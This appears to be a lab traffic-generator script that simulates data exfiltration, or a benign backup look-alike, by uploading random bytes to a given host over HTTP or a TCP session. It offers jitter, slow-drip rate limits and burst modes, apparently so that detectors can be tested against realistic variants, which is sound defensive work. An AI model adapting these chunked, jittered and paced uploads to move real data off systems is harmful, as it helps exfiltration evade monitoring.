"""Bulk upload to an outside host: data exfiltration (attack) or a cloud backup (benign look-alike).

  exfil.py --host IP --total-mb N --chunk-kb K [--mode http|tcp] [--port P] [--interval S]
           [--jitter F] [--rate-kbps R] [--duration S] [--burst N] [--seed N]
Each chunk is its own connection: an HTTP POST (mode http) or an "HTTPS-like" TCP session
(mode tcp, inet_host --tcp). --interval/--jitter space the chunks (seeded); --rate-kbps paces each
upload; --duration stops early (slow-drip variants); --burst N sends N chunks back-to-back before
each --interval pause (bursty exfiltration). Stops at --total-mb.
"""

import argparse
import os
import random
import sys
import time

sys.path.insert(0, "/lab")
from labnet import http, jittered, tcp_exchange  # noqa: E402

p = argparse.ArgumentParser()
p.add_argument("--host", required=True)
p.add_argument("--total-mb", type=float, required=True)
p.add_argument("--chunk-kb", type=int, default=1024)
p.add_argument("--mode", choices=["http", "tcp"], default="http")
p.add_argument("--port", type=int)
p.add_argument("--path", default="/upload")
p.add_argument("--interval", type=float, default=0.5)
p.add_argument("--jitter", type=float, default=0.0)
p.add_argument("--rate-kbps", type=float, default=0.0)
p.add_argument("--duration", type=float, default=0.0)
p.add_argument("--burst", type=int, default=1)
p.add_argument("--seed", type=int, default=1)
a = p.parse_args()
rng = random.Random(a.seed)
port = a.port or (80 if a.mode == "http" else 443)
total = int(a.total_mb * 1024 * 1024)
chunk = a.chunk_kb * 1024
deadline = time.time() + a.duration if a.duration else float("inf")

sent = i = 0
while sent < total and time.time() < deadline:
    n = min(chunk, total - sent)
    try:
        if a.mode == "http":
            http(f"http://{a.host}:{port}{a.path}?part={i}", data=os.urandom(n),
                 headers={"Content-Type": "application/octet-stream"}, timeout=60)
        else:
            tcp_exchange(a.host, port, upload=n, reply=256, rate_kbps=a.rate_kbps, timeout=60)
        sent += n
    except OSError as exc:
        print("upload error:", exc, file=sys.stderr)
    i += 1
    if sent < total and i % max(1, a.burst) == 0:
        time.sleep(jittered(rng, a.interval, a.jitter) if a.interval > 0 else 0)
print(f"uploaded {sent / 1e6:.1f} MB in {i} connection(s) to {a.host}:{port} ({a.mode})")
